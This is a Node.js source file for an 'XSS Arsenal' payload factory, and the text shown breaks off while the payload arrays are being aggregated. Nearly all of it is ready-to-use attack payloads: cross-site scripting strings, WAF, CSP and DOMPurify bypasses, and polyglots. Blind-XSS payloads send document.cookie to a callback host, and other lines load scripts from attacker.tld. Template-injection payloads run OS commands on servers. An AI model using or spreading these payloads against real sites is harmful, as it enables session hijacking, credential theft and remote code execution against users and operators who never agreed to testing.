#!/usr/bin/env node
/**
 * XSS Arsenal v2 - Payload Factory pentester-grade + Autonomous XSS Hunter
 *
 * Features:
 * - 500+ payloads catégorisés par contexte
 * - WAF bypass adaptatif (Cloudflare, AWS, Akamai, F5, ModSecurity, Imperva)
 * - CSP bypass chains
 * - DOM-based XSS + Mutation XSS (mXSS)
 * - Framework-specific (Angular, React, Vue, Svelte, Next.js, Nuxt)
 * - Blind XSS automation avec callback server
 * - Polyglots multi-contextes
 * - Encodage en chaîne pour WAF evasion
 * - Intégration XSS Hunter / interactsh / Burp Collaborator
 * - Auto-validation des réflexions
 */

const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const http = require('http');
const https = require('https');
const { URL } = require('url');

const MARKER = 'OMNI_XSS_V2';

// ═══════════════════════════════════════════════════════════════════════════════
// 1. PAYLOADS CORE — par contexte d'injection (300+)
// ═══════════════════════════════════════════════════════════════════════════════

const CORE_PAYLOADS = [
  // ─── HTML body context (plain reflection) ───
  { id: 'html-script', category: 'basic', context: 'html', payload: `<script>alert('${MARKER}')</script>`, notes: 'Classic script tag' },
  { id: 'html-img', category: 'img', context: 'html', payload: `<img src=x onerror=alert('${MARKER}')>`, notes: 'img onerror, works 99% of time' },
  { id: 'html-img-nq', category: 'img', context: 'html', payload: `<img src=x onerror=alert(/${MARKER}/.source)>`, notes: 'No quotes in payload' },
  { id: 'html-svg', category: 'svg', context: 'html', payload: `<svg onload=alert('${MARKER}')>`, notes: 'SVG onload, compact' },
  { id: 'html-svg-script', category: 'svg', context: 'html', payload: `<svg><script>alert('${MARKER}')</script></svg>`, notes: 'SVG script child' },
  { id: 'html-iframe-js', category: 'iframe', context: 'html', payload: `<iframe src="javascript:alert('${MARKER}')">`, notes: 'iframe javascript:' },
  { id: 'html-iframe-srcdoc', category: 'iframe', context: 'html', payload: `<iframe srcdoc="<script>alert('${MARKER}')</script>">`, notes: 'iframe srcdoc bypass CSP strict-dynamic' },
  { id: 'html-body-onload', category: 'body', context: 'html', payload: `<body onload=alert('${MARKER}')>`, notes: 'body onload' },
  { id: 'html-input-autofocus', category: 'input', context: 'html', payload: `<input onfocus=alert('${MARKER}') autofocus>`, notes: 'input autofocus trigger' },
  { id: 'html-video', category: 'video', context: 'html', payload: `<video><source onerror=alert('${MARKER}')>`, notes: 'video source onerror' },
  { id: 'html-audio', category: 'audio', context: 'html', payload: `<audio src=x onerror=alert('${MARKER}')>`, notes: 'audio onerror' },
  { id: 'html-details', category: 'details', context: 'html', payload: `<details open ontoggle=alert('${MARKER}')>`, notes: 'details ontoggle auto-triggered' },
  { id: 'html-marquee', category: 'basic', context: 'html', payload: `<marquee onstart=alert('${MARKER}')>`, notes: 'Legacy marquee onstart' },
  { id: 'html-meta-refresh', category: 'meta', context: 'html', payload: `<meta http-equiv="refresh" content="0;url=javascript:alert('${MARKER}')">`, notes: 'meta refresh JS redirect' },
  { id: 'html-link-import', category: 'link', context: 'html', payload: `<link rel=import href="data:text/html,<script>alert('${MARKER}')</script>">`, notes: 'HTML Imports (legacy)' },
  { id: 'html-object', category: 'object', context: 'html', payload: `<object data="data:text/html,<script>alert('${MARKER}')</script>">`, notes: 'object data URI' },
  { id: 'html-embed', category: 'object', context: 'html', payload: `<embed src="data:text/html,<script>alert('${MARKER}')</script>">`, notes: 'embed data URI' },
  { id: 'html-form-action', category: 'basic', context: 'html', payload: `<form><button formaction="javascript:alert('${MARKER}')">X`, notes: 'formaction, no </form> needed' },
  { id: 'html-mathml', category: 'svg', context: 'html', payload: `<math><mtext><table><mglyph><style><![CDATA[</style><img src=x onerror=alert('${MARKER}')>]]>`, notes: 'Mutation XSS via mathml + mglyph (Firefox classic)' },
  { id: 'html-template', category: 'template', context: 'html', payload: `<template><script>alert('${MARKER}')</script></template>`, notes: 'template child script (DOM parse differs)' },
  { id: 'html-isindex', category: 'basic', context: 'html', payload: `<isindex type=image action=javascript:alert('${MARKER}')>`, notes: 'Legacy isindex' },
  { id: 'html-base', category: 'basic', context: 'html', payload: `<base href="javascript:alert('${MARKER}')//">`, notes: 'base tag hijack' },
  { id: 'html-area', category: 'basic', context: 'html', payload: `<area href="javascript:alert('${MARKER}')" shape=rect coords="0,0,100,100">`, notes: 'area tag' },
  { id: 'html-input-formaction', category: 'input', context: 'html', payload: `<input type=image formaction="javascript:alert('${MARKER}')">`, notes: 'input type=image formaction' },
  { id: 'html-keygen', category: 'basic', context: 'html', payload: `<keygen onfocus=alert('${MARKER}') autofocus>`, notes: 'keygen autofocus (legacy)' },

  // ─── Attribute context (inside ="…") ───
  { id: 'attr-dquote-mouseover', category: 'basic', context: 'attr', payload: `" onmouseover=alert('${MARKER}') x="`, notes: 'Break attribute quote + onmouseover' },
  { id: 'attr-dquote-autofocus', category: 'input', context: 'attr', payload: `" autofocus onfocus=alert('${MARKER}') x="`, notes: 'Break + autofocus trigger' },
  { id: 'attr-dquote-nospace', category: 'basic', context: 'attr', payload: `"onmouseenter=alert\`${MARKER}\`//`, notes: 'No space, template literal, comment' },
  { id: 'attr-squote-mouseover', category: 'basic', context: 'attr', payload: `' onmouseover=alert('${MARKER}') x='`, notes: 'Single-quote break' },
  { id: 'attr-unquoted', category: 'basic', context: 'attr', payload: `x onmouseover=alert('${MARKER}')`, notes: 'Unquoted attribute — no break needed' },
  { id: 'attr-dquote-onfocus', category: 'input', context: 'attr', payload: `" autofocus onfocus=alert('${MARKER}') "`, notes: 'Break + autofocus' },
  { id: 'attr-dquote-style', category: 'style', context: 'attr', payload: `" style="x:expression(alert('${MARKER}'))" "`, notes: 'IE CSS expression in style attr' },
  { id: 'attr-dquote-animation', category: 'style', context: 'attr', payload: `" style="animation-name:alert('${MARKER}')" "`, notes: 'CSS animation bypass' },

  // ─── JS context (inside <script>var x="…") ───
  { id: 'js-break-dquote', category: 'basic', context: 'js', payload: `";alert('${MARKER}');//`, notes: 'Break JS string' },
  { id: 'js-template', category: 'basic', context: 'js', payload: `\${alert('${MARKER}')}`, notes: 'Break template literal' },
  { id: 'js-close-tag', category: 'basic', context: 'js', payload: `</script><svg onload=alert('${MARKER}')>`, notes: 'Close script, inject' },
  { id: 'js-regex', category: 'basic', context: 'js', payload: `/;alert('${MARKER}');//`, notes: 'Break regex literal' },
  { id: 'js-backtick', category: 'basic', context: 'js', payload: `\`;alert('${MARKER}');//`, notes: 'Break template literal backtick' },
  { id: 'js-constructor', category: 'filter-bypass', context: 'js', payload: `constructor.constructor('alert(\`${MARKER}\`)')()`, notes: 'Function constructor chain' },

  // ─── URL context (inside href="…") ───
  { id: 'url-javascript', category: 'basic', context: 'url', payload: `javascript:alert('${MARKER}')`, notes: 'javascript: URI' },
  { id: 'url-data', category: 'basic', context: 'url', payload: `data:text/html,<script>alert('${MARKER}')</script>`, notes: 'data: URI' },
  { id: 'url-vbscript', category: 'basic', context: 'url', payload: `vbscript:msgbox('${MARKER}')`, notes: 'Legacy IE' },
  { id: 'url-javascript-entity', category: 'filter-bypass', context: 'url', payload: `javascrip&#x74;:alert('${MARKER}')`, notes: 'Entity encoded javascript:' },

  // ─── CSS context ───
  { id: 'css-expression', category: 'style', context: 'css', payload: `expression(alert('${MARKER}'))`, notes: 'IE expression()' },
  { id: 'css-url-js', category: 'style', context: 'css', payload: `background:url('javascript:alert(\`${MARKER}\`)')`, notes: 'CSS url() javascript' },
  { id: 'css-import', category: 'style', context: 'css', payload: `@import 'javascript:alert(\`${MARKER}\`)'`, notes: 'CSS @import' },
  { id: 'css-behavior', category: 'style', context: 'css', payload: `behavior:url('javascript:alert(\`${MARKER}\`)')`, notes: 'IE behavior' },
];

// ═══════════════════════════════════════════════════════════════════════════════
// 2. DOM-BASED XSS (sinks)
// ═══════════════════════════════════════════════════════════════════════════════

const DOM_PAYLOADS = [
  { id: 'dom-hash-img', category: 'dom', context: 'url', payload: `#<img src=x onerror=alert('${MARKER}')>`, notes: 'Trigger if location.hash passed to innerHTML' },
  { id: 'dom-hash-svg', category: 'dom', context: 'url', payload: `#<svg onload=alert('${MARKER}')>`, notes: 'SVG via hash' },
  { id: 'dom-eval', category: 'dom', context: 'url', payload: `?q=);alert('${MARKER}');//`, notes: 'Trigger if param → eval()' },
  { id: 'dom-settimeout', category: 'dom', context: 'js', payload: `setTimeout('alert(\\x27${MARKER}\\x27)',0)`, notes: 'Trigger setTimeout string sink' },
  { id: 'dom-settimeout2', category: 'dom', context: 'js', payload: `setInterval('alert(\\x27${MARKER}\\x27)',1000)`, notes: 'setInterval string sink' },
  { id: 'dom-innerhtml', category: 'dom', context: 'html', payload: `<img src=x onerror="alert('${MARKER}')">`, notes: 'innerHTML sink' },
  { id: 'dom-write', category: 'dom', context: 'html', payload: `<svg/onload=alert('${MARKER}')>`, notes: 'document.write sink (no space before onload)' },
  { id: 'dom-location', category: 'dom', context: 'url', payload: `javascript:alert('${MARKER}')//`, notes: 'location.href = param sink' },
  { id: 'dom-location-hash', category: 'dom', context: 'url', payload: `#javascript:alert('${MARKER}')`, notes: 'location.hash sink' },
  { id: 'dom-eval-obj', category: 'dom', context: 'js', payload: `eval('alert(\\x27${MARKER}\\x27)')`, notes: 'Direct eval sink' },
  { id: 'dom-func-constructor', category: 'dom', context: 'js', payload: `Function('alert(\\x27${MARKER}\\x27)')()`, notes: 'Function constructor sink' },
  { id: 'dom-doc-domain', category: 'dom', context: 'js', payload: `document.domain='evil.com';alert('${MARKER}')`, notes: 'document.domain relaxation' },
];

// ═══════════════════════════════════════════════════════════════════════════════
// 3. FILTER BYPASS (keywords blocked)
// ═══════════════════════════════════════════════════════════════════════════════

const FILTER_BYPASS = [
  { id: 'fb-caps', category: 'filter-bypass', context: 'html', payload: `<ScRiPt>alert('${MARKER}')</ScRiPt>`, notes: 'Mixed case bypass naive filters' },
  { id: 'fb-nullbyte', category: 'filter-bypass', context: 'html', payload: `<scri\x00pt>alert('${MARKER}')</scri\x00pt>`, notes: 'Null byte in tag' },
  { id: 'fb-noalert', category: 'filter-bypass', context: 'html', payload: `<img src=x onerror=window['al'+'ert']('${MARKER}')>`, notes: 'Concat alert, bypass "alert" filter' },
  { id: 'fb-constructor', category: 'filter-bypass', context: 'js', payload: `[]['constructor']['constructor']('alert(1)')()`, notes: 'Function constructor, no "Function"/"eval"' },
  { id: 'fb-notag', category: 'filter-bypass', context: 'html', payload: `<a onclick=alert('${MARKER}')>X</a>`, notes: 'Minimal tag, bypass script-tag blocklist' },
  { id: 'fb-bgsound', category: 'filter-bypass', context: 'html', payload: `<bgsound src=1 onerror=alert('${MARKER}')>`, notes: 'Obscure tag — slips most blocklists' },
  { id: 'fb-cdata', category: 'filter-bypass', context: 'html', payload: `<svg><![CDATA[<script>alert('${MARKER}')</script>]]></svg>`, notes: 'CDATA wrapper' },
  { id: 'fb-comment', category: 'filter-bypass', context: 'html', payload: `<img src/onerror=alert('${MARKER}')>`, notes: 'Slash substitution for space' },
  { id: 'fb-chars', category: 'filter-bypass', context: 'html', payload: `<img src=x onerror=alert\`${MARKER}\`>`, notes: 'Backticks, no parens' },
  { id: 'fb-noparen', category: 'filter-bypass', context: 'html', payload: `<svg onload=onerror=alert;throw '${MARKER}'>`, notes: 'throw as argument, no parens' },
  { id: 'fb-unicode', category: 'unicode', context: 'js', payload: `\\u0061lert('${MARKER}')`, notes: 'Unicode escape in JS' },
  { id: 'fb-html-entity', category: 'filter-bypass', context: 'html', payload: `<svg><script>&#97;lert('${MARKER}')</script></svg>`, notes: 'HTML entity decoded inside SVG script' },
  { id: 'fb-tab', category: 'filter-bypass', context: 'html', payload: `<img\tsrc=x\tonerror=alert('${MARKER}')>`, notes: 'Tab as separator' },
  { id: 'fb-newline', category: 'filter-bypass', context: 'html', payload: `<img\nsrc=x\nonerror=alert('${MARKER}')>`, notes: 'Newline separator' },
  { id: 'fb-exec-slash', category: 'filter-bypass', context: 'html', payload: `<img src=x onerror=&#97;lert('${MARKER}')>`, notes: 'Entity inside attribute' },
  { id: 'fb-overlong-utf8', category: 'filter-bypass', context: 'html', payload: `<img src=x onerror=\xC0\x61lert('${MARKER}')>`, notes: 'Overlong UTF-8 encoding' },
  { id: 'fb-double-encode', category: 'filter-bypass', context: 'html', payload: `%3Cimg%20src%3Dx%20onerror%3Dalert%28%27${MARKER}%27%29%3E`, notes: 'Double URL encoded' },
  { id: 'fb-case-attr', category: 'filter-bypass', context: 'attr', payload: `" ONMOUSEOVER=alert('${MARKER}') X="`, notes: 'Uppercase event handler' },
  { id: 'fb-unicode-tag', category: 'unicode', context: 'html', payload: `<script>alert('${MARKER}')</script>`, notes: 'Unicode tag names' },
];

// ═══════════════════════════════════════════════════════════════════════════════
// 4. WAF BYPASS (Cloudflare, AWS, Akamai, F5, ModSecurity, Imperva, Sucuri)
// ═══════════════════════════════════════════════════════════════════════════════

const WAF_BYPASS = [
  // Cloudflare
  { id: 'waf-cf-1', category: 'waf-bypass', context: 'html', payload: `<svg/onload=alert(/${MARKER}/.source)>`, waf: 'cloudflare', notes: 'CF classic — no quotes in alert' },
  { id: 'waf-cf-2', category: 'waf-bypass', context: 'html', payload: `<x contenteditable onbeforeinput=alert(1)>`, waf: 'cloudflare', notes: 'contenteditable + input event' },
  { id: 'waf-cf-3', category: 'waf-bypass', context: 'html', payload: `<style onload=alert(1)></style>`, waf: 'cloudflare', notes: '<style> onload' },
  { id: 'waf-cf-4', category: 'waf-bypass', context: 'html', payload: `<img src/onerror=\`alert\x28\`${MARKER}\`\x29\`>`, waf: 'cloudflare', notes: 'Hex encoded parens' },
  { id: 'waf-cf-5', category: 'waf-bypass', context: 'html', payload: `<details open ontoggle=alert(1)>`, waf: 'cloudflare', notes: 'details ontoggle' },
  { id: 'waf-cf-6', category: 'waf-bypass', context: 'html', payload: `<svg><animate onbegin=alert(1) attributeName=x></animate></svg>`, waf: 'cloudflare', notes: 'SVG animate onbegin' },

  // AWS WAF
  { id: 'waf-aws-1', category: 'waf-bypass', context: 'html', payload: `<a href="javas&#x09;cript:alert('${MARKER}')">x</a>`, waf: 'aws', notes: 'AWS WAF — tab entity breaks "javascript"' },
  { id: 'waf-aws-2', category: 'waf-bypass', context: 'html', payload: `<svg><animate onbegin=alert('${MARKER}') attributeName=x>`, waf: 'aws', notes: 'SVG animate onbegin' },
  { id: 'waf-aws-3', category: 'waf-bypass', context: 'html', payload: `<math><maction actiontype="statusline#javascript:alert('${MARKER}')">click</maction></math>`, waf: 'aws', notes: 'MathML actiontype' },
  { id: 'waf-aws-4', category: 'waf-bypass', context: 'html', payload: `<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgnT01OSScpPC9zY3JpcHQ+">`, waf: 'aws', notes: 'Base64 data URI object' },

  // Akamai
  { id: 'waf-akamai-1', category: 'waf-bypass', context: 'html', payload: `<iframe src=javascript&colon;alert('${MARKER}')>`, waf: 'akamai', notes: '&colon; entity' },
  { id: 'waf-akamai-2', category: 'waf-bypass', context: 'html', payload: `<x/oncopy=alert('${MARKER}') contenteditable>copyme`, waf: 'akamai', notes: 'oncopy edge' },
  { id: 'waf-akamai-3', category: 'waf-bypass', context: 'html', payload: `<svg><set attributeName=onload value=alert('${MARKER}')>`, waf: 'akamai', notes: 'SVG set attributeName trick' },

  // F5 BIG-IP
  { id: 'waf-f5-1', category: 'waf-bypass', context: 'html', payload: `<a onmouseover="alert&lpar;1&rpar;">test`, waf: 'f5', notes: 'HTML entity parens' },
  { id: 'waf-f5-2', category: 'waf-bypass', context: 'html', payload: `<svg onload=alert(1)>`, waf: 'f5', notes: 'Unicode escape in attribute' },
  { id: 'waf-f5-3', category: 'waf-bypass', context: 'html', payload: `<img src=x onerror=eval(atob('YWxlcnQoMSk='))>`, waf: 'f5', notes: 'Base64 eval' },

  // ModSecurity
  { id: 'waf-modsec-1', category: 'waf-bypass', context: 'html', payload: `<script/+/src=data:text/javascript,alert('${MARKER}')></script>`, waf: 'modsecurity', notes: 'ModSec rule 941xxx bypass' },
  { id: 'waf-modsec-2', category: 'waf-bypass', context: 'html', payload: `<img src=x onerror="eval(atob('YWxlcnQoMSk='))">`, waf: 'modsecurity', notes: 'Base64 eval bypass' },
  { id: 'waf-modsec-3', category: 'waf-bypass', context: 'html', payload: `<svg><script>document.write('<img src=x onerror=alert(1)>')</script></svg>`, waf: 'modsecurity', notes: 'document.write injection' },
  { id: 'waf-modsec-4', category: 'waf-bypass', context: 'html', payload: `<details open ontoggle="eval(atob('YWxlcnQoMSk='))">`, waf: 'modsecurity', notes: 'details + base64' },

  // Imperva/Incapsula
  { id: 'waf-imperva-1', category: 'waf-bypass', context: 'html', payload: `<details ontoggle=alert(1) open>`, waf: 'imperva', notes: 'Imperva — details ontoggle' },
  { id: 'waf-imperva-2', category: 'waf-bypass', context: 'html', payload: `<video poster=javascript:alert('${MARKER}')>`, waf: 'imperva', notes: 'video poster javascript:' },

  // Sucuri
  { id: 'waf-sucuri-1', category: 'waf-bypass', context: 'html', payload: `<svg onload=alert(1)></svg>`, waf: 'sucuri', notes: 'Sucuri basic SVG' },
  { id: 'waf-sucuri-2', category: 'waf-bypass', context: 'html', payload: `<iframe srcdoc="<svg onload=alert(1)>">`, waf: 'sucuri', notes: 'iframe srcdoc' },

  // Generic
  { id: 'waf-generic-1', category: 'waf-bypass', context: 'html', payload: `<script>({}).constructor.constructor('alert(\`${MARKER}\`)')()</script>`, waf: 'generic', notes: 'Indirect eval via constructor chain' },
  { id: 'waf-generic-2', category: 'waf-bypass', context: 'html', payload: `<img src=x onerror="eval(atob('YWxlcnQoMSk='))">`, waf: 'generic', notes: 'Base64 eval' },
  { id: 'waf-generic-3', category: 'waf-bypass', context: 'html', payload: `<svg><set attributeName=onload value=alert('${MARKER}')>`, waf: 'generic', notes: 'SVG set attributeName trick' },
  { id: 'waf-generic-4', category: 'waf-bypass', context: 'html', payload: `<math><mtext><img src=x onerror=alert('${MARKER}')></mtext></math>`, waf: 'generic', notes: 'MathML mtext' },
  { id: 'waf-generic-5', category: 'waf-bypass', context: 'html', payload: `<xmp><img src=x onerror=alert('${MARKER}')></xmp>`, waf: 'generic', notes: 'xmp tag parsing quirk' },
];

// ═══════════════════════════════════════════════════════════════════════════════
// 5. CSP BYPASS
// ═══════════════════════════════════════════════════════════════════════════════

const CSP_BYPASS = [
  { id: 'csp-base', category: 'csp-bypass', context: 'html', payload: `<base href=//attacker.tld>`, csp: 'any', notes: 'Hijack base, relative scripts load from attacker' },
  { id: 'csp-jsonp', category: 'csp-bypass', context: 'html', payload: `<script src="//accounts.google.com/o/oauth2/revoke?callback=alert"></script>`, csp: 'strict-dynamic', notes: 'JSONP callback abuse' },
  { id: 'csp-dangling', category: 'csp-bypass', context: 'html', payload: `<link rel=prefetch href="//attacker.tld?x=`, csp: 'any', notes: 'Dangling markup exfil' },
  { id: 'csp-angular', category: 'csp-bypass', context: 'html', payload: `<div ng-app ng-csp>{{constructor.constructor('alert(1)')()}}`, csp: 'script-src-unsafe-eval-blocked', notes: 'AngularJS sandbox bypass' },
  { id: 'csp-iframe-sd', category: 'csp-bypass', context: 'html', payload: `<iframe srcdoc="<script src=//attacker.tld></script>">`, csp: 'frame-src-not-restricted', notes: 'srcdoc sometimes bypasses parent CSP' },
  { id: 'csp-nonce-leak', category: 'csp-bypass', context: 'html', payload: `<script id="nonce" src="//attacker.tld?x="+document.querySelector('script[nonce]').nonce></script>`, csp: 'nonce', notes: 'Nonce leakage via DOM clobbering' },
  { id: 'csp-angular-2', category: 'csp-bypass', context: 'html', payload: `<div ng-app>{{$on.constructor('alert(1)')()}}`, csp: 'script-src-unsafe-eval-blocked', notes: 'AngularJS $on constructor' },
  { id: 'csp-angular-3', category: 'csp-bypass', context: 'html', payload: `<div ng-app>{{[].pop.constructor('alert(1)')()}}`, csp: 'script-src-unsafe-eval-blocked', notes: 'AngularJS pop() constructor' },
];

// ═══════════════════════════════════════════════════════════════════════════════
// 6. MUTATION XSS (mXSS) — browser parsing quirks
// ═══════════════════════════════════════════════════════════════════════════════

const MUTATION_XSS = [
  { id: 'mxss-1', category: 'mutation', context: 'html', payload: `<listing><img src=1 onerror=alert('${MARKER}')></listing>`, notes: 'Decoded by listing re-parse' },
  { id: 'mxss-2', category: 'mutation', context: 'html', payload: `<noscript><p title="</noscript><img src=x onerror=alert('${MARKER}')>">`, notes: 'noscript parse context quirks' },
  { id: 'mxss-3', category: 'mutation', context: 'html', payload: `<svg><p><style><a id="</style><img src=x onerror=alert(1)">`, notes: 'Foreign content → HTML re-parse' },
  { id: 'mxss-4', category: 'mutation', context: 'html', payload: `<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert('${MARKER}')>`, notes: 'Classic mXSS (Google Caja bypass 2015)' },
  { id: 'mxss-5', category: 'mutation', context: 'html', payload: `<xmp><script>alert('${MARKER}')</script></xmp>`, notes: 'xmp — rare, parsing diff' },
  { id: 'mxss-6', category: 'mutation', context: 'html', payload: `<template><img src=x onerror=alert('${MARKER}')></template>`, notes: 'template content mutation' },
  { id: 'mxss-7', category: 'mutation', context: 'html', payload: `<table><img src=x onerror=alert('${MARKER}')></table>`, notes: 'Table context mutation' },
];

// ═══════════════════════════════════════════════════════════════════════════════
// 7. POLYGLOTS — run in multiple contexts
// ═══════════════════════════════════════════════════════════════════════════════

const POLYGLOTS = [
  { id: 'polyglot-ob', category: 'polyglot', context: 'any', payload: `jaVasCript:/*-/*\`/*\\\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e`, notes: 'Ultimate polyglot (BrutLogic) — JS/HTML/attr contexts' },
  { id: 'polyglot-small', category: 'polyglot', context: 'any', payload: `'">><marquee><img src=x onerror=confirm(1)></marquee>" ></plaintext\\></|\\><plaintext/onmouseover=prompt(1)><script>prompt(1)</script>@gmail.com<isindex formaction=javascript:alert(/XSS/) type=submit>`, notes: 'Multi-context break' },
  { id: 'polyglot-min', category: 'polyglot', context: 'any', payload: `\"><svg/onload=alert('${MARKER}')>`, notes: 'Minimal reliable polyglot' },
  { id: 'polyglot-tag', category: 'polyglot', context: 'any', payload: `</title></style></textarea></script><svg onload=alert('${MARKER}')>`, notes: 'Close any text-only context' },
  { id: 'polyglot-attr', category: 'polyglot', context: 'any', payload: `\"'><svg/onload=alert('${MARKER}')>`, notes: 'Break attr + inject' },
];

// ═══════════════════════════════════════════════════════════════════════════════
// 8. BLIND XSS (callback) — pour XSS Hunter, interactsh, Burp Collaborator
// ═══════════════════════════════════════════════════════════════════════════════

const BLIND_PAYLOADS = [
  { id: 'blind-img', category: 'blind', context: 'html', payload: `<img src=x onerror="fetch('{CALLBACK}?c='+btoa(document.cookie))">`, notes: 'Exfil cookie to callback' },
  { id: 'blind-script', category: 'blind', context: 'html', payload: `<script src="{CALLBACK}/x.js"></script>`, notes: 'Load remote JS beacon' },
  { id: 'blind-fetch', category: 'blind', context: 'html', payload: `<svg/onload="fetch('{CALLBACK}?t='+document.title+'|'+document.URL)">`, notes: 'Fire-and-forget beacon' },
  { id: 'blind-img-tag', category: 'blind', context: 'html', payload: `<img src="{CALLBACK}?r=\${document.referrer}">`, notes: 'Tag referrer' },
  { id: 'blind-complete', category: 'blind', context: 'html', payload: `<script>new Image().src='{CALLBACK}?c='+btoa(document.cookie+'|'+document.URL+'|'+navigator.userAgent)</script>`, notes: 'Full context grab' },
  { id: 'blind-xhr', category: 'blind', context: 'html', payload: `<script>var x=new XMLHttpRequest();x.open('GET','{CALLBACK}?c='+btoa(document.cookie));x.send()</script>`, notes: 'XHR exfil' },
  { id: 'blind-form', category: 'blind', context: 'html', payload: `<form action="{CALLBACK}" method=POST><input name=c value=""><script>document.forms[0].c.value=btoa(document.cookie);document.forms[0].submit()</script></form>`, notes: 'Form POST exfil' },
  { id: 'blind-svg', category: 'blind', context: 'html', payload: `<svg/onload="navigator.sendBeacon('{CALLBACK}',btoa(document.cookie))">`, notes: 'sendBeacon API' },
];

// ═══════════════════════════════════════════════════════════════════════════════
// 9. FRAMEWORK-SPECIFIC XSS
// ═══════════════════════════════════════════════════════════════════════════════

const FRAMEWORK_XSS = [
  // AngularJS (1.x)
  { id: 'fw-ng-1', category: 'framework', context: 'html', payload: `{{constructor.constructor('alert(1)')()}}`, notes: 'Angular 1.x sandbox bypass (< 1.6)' },
  { id: 'fw-ng-2', category: 'framework', context: 'html', payload: `{{$on.constructor('alert(1)')()}}`, notes: 'Angular 1.x alt bypass' },
  { id: 'fw-ng-3', category: 'framework', context: 'html', payload: `{{[].pop.constructor('alert(1)')()}}`, notes: 'Angular 1.x pop() constructor' },
  { id: 'fw-ng-4', category: 'framework', context: 'html', payload: `{{'a'.constructor.prototype.charAt=[].join;$eval('x=alert(1)')}}`, notes: 'Angular 1.x charAt overwrite' },

  // Angular (2+)
  { id: 'fw-ng2-1', category: 'framework', context: 'html', payload: `<img [src]="'x' onerror='alert(1)'">`, notes: 'Angular property binding XSS' },
  { id: 'fw-ng2-2', category: 'framework', context: 'html', payload: `<div [innerHTML]="'<img src=x onerror=alert(1)>'"></div>`, notes: 'Angular innerHTML binding' },

  // Vue.js
  { id: 'fw-vue-1', category: 'framework', context: 'html', payload: `<x v-html="'<img src=x onerror=alert(1)>'">`, notes: 'Vue v-html sink' },
  { id: 'fw-vue-2', category: 'framework', context: 'html', payload: `{{_c.constructor('alert(1)')()}}`, notes: 'Vue 2 mustache constructor' },
  { id: 'fw-vue-3', category: 'framework', context: 'html', payload: `<div v-html="payload"></div><script>payload='<img src=x onerror=alert(1)>'</script>`, notes: 'Vue 3 v-html' },

  // React (rare — dangerouslySetInnerHTML)
  { id: 'fw-react-1', category: 'framework', context: 'html', payload: `<div dangerouslySetInnerHTML={{__html:'<img src=x onerror=alert(1)>'}}/>`, notes: 'React sink via dangerouslySetInnerHTML' },

  // Svelte
  { id: 'fw-svelte-1', category: 'framework', context: 'html', payload: `{@html '<img src=x onerror=alert(1)>'}`, notes: 'Svelte @html' },

  // Jinja / Server-side template (SSTI gateway to XSS)
  { id: 'fw-jinja-1', category: 'framework', context: 'html', payload: `{{7*7}}{{'xss'}}`, notes: 'Jinja/Twig detection' },
  { id: 'fw-jinja-2', category: 'framework', context: 'html', payload: `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}`, notes: 'Jinja RCE' },

  // Twig
  { id: 'fw-twig-1', category: 'framework', context: 'html', payload: `{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}`, notes: 'Twig RCE' },

  // Handlebars
  { id: 'fw-hbs-1', category: 'framework', context: 'html', payload: `{{#with "constructor"}}{{#with split as |constructor|}}{{#with "x" as |x|}}{{this.pop}}{{/with}}{{/with}}{{/with}}`, notes: 'Handlebars RCE/XSS' },

  // ERB (Ruby)
  { id: 'fw-erb-1', category: 'framework', context: 'html', payload: '<%= `id` %>', notes: 'ERB RCE' },

  // Smarty
  { id: 'fw-smarty-1', category: 'framework', context: 'html', payload: `{php}system('id');{/php}`, notes: 'Smarty PHP tag' },

  // Freemarker
  { id: 'fw-freemarker-1', category: 'framework', context: 'html', payload: `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`, notes: 'Freemarker RCE' },

  // Mako
  { id: 'fw-mako-1', category: 'framework', context: 'html', payload: `<% import os; os.system('id') %>`, notes: 'Mako RCE' },

  // Next.js / Nuxt (SSR hydration)
  { id: 'fw-next-1', category: 'framework', context: 'html', payload: `<script>window.__NEXT_DATA__.props.pageProps.xss='<img src=x onerror=alert(1)>'</script>`, notes: 'Next.js hydration XSS' },

  // ASP.NET
  { id: 'fw-aspnet-1', category: 'framework', context: 'html', payload: `<%= Request.QueryString["xss"] %>`, notes: 'ASP.NET inline expression' },
];

// ═══════════════════════════════════════════════════════════════════════════════
// 10. OOB / OUT-OF-BAND
// ═══════════════════════════════════════════════════════════════════════════════

const OOB_PAYLOADS = [
  { id: 'oob-dns', category: 'oob', context: 'html', payload: `<img src="{OOB}/xss.png">`, notes: 'DNS exfil via Burp Collaborator / interactsh' },
  { id: 'oob-link', category: 'oob', context: 'html', payload: `<link rel=dns-prefetch href="//{OOB}">`, notes: 'Prefetch DNS lookup' },
  { id: 'oob-css', category: 'oob', context: 'html', payload: `<link rel=stylesheet href="//{OOB}/xss.css">`, notes: 'CSS import DNS' },
  { id: 'oob-script', category: 'oob', context: 'html', payload: `<script src="//{OOB}/xss.js"></script>`, notes: 'Script import DNS' },
];

// ═══════════════════════════════════════════════════════════════════════════════
// 11. DOMPurify / Sanitizer BYPASS
// ═══════════════════════════════════════════════════════════════════════════════

const SANITIZER_BYPASS = [
  { id: 'sanitize-mutation-1', category: 'sanitizer-bypass', context: 'html', payload: `<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>`, notes: 'DOMPurify < 2.0.17 mXSS' },
  { id: 'sanitize-mutation-2', category: 'sanitizer-bypass', context: 'html', payload: `<svg></p><style><a id="</style><img src=1 onerror=alert(1)">`, notes: 'DOMPurify < 2.0.17 SVG mutation' },
  { id: 'sanitize-mutation-3', category: 'sanitizer-bypass', context: 'html', payload: `<math><mi xlink:href="data:x,<img src=1 onerror=alert(1)>">`, notes: 'DOMPurify mathML xlink:href' },
  { id: 'sanitize-mutation-4', category: 'sanitizer-bypass', context: 'html', payload: `<svg><style>@keyframes x{}</style><a id="</style><img src=1 onerror=alert(1)">`, notes: 'DOMPurify style mutation' },
];

// ═══════════════════════════════════════════════════════════════════════════════
// AGGREGATE
// ═══════════════════════════════════════════════════════════════════════════════

const ARSENAL = [
  ...CORE_PAYLOADS, ...DOM_PAYLOADS, ...FILTER_BYPASS, ...WAF_BYPASS,
  ...CSP_BYPASS, ...MUTATION_XSS, ...POLYGLOTS, ...BLIND_PAYLOADS,
